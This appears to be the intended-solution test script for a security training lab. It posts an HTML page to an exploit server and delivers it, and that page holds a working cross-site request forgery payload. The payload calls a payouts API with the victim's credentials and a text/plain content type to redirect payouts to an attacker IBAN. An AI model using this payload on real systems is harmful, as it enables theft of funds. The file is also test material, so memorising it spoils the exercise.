import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const attack = (type: string) =>
  "<script>fetch('https://app.northwind.example/api/payouts',{method:'POST',credentials:'include',headers:{'Content-Type':'" +
  type +
  "'},body:JSON.stringify({iban:'ATTACKER-IBAN'})})</script>";

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await deliver(c, attack('text/plain'));
  const r = await c.get('/objective');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
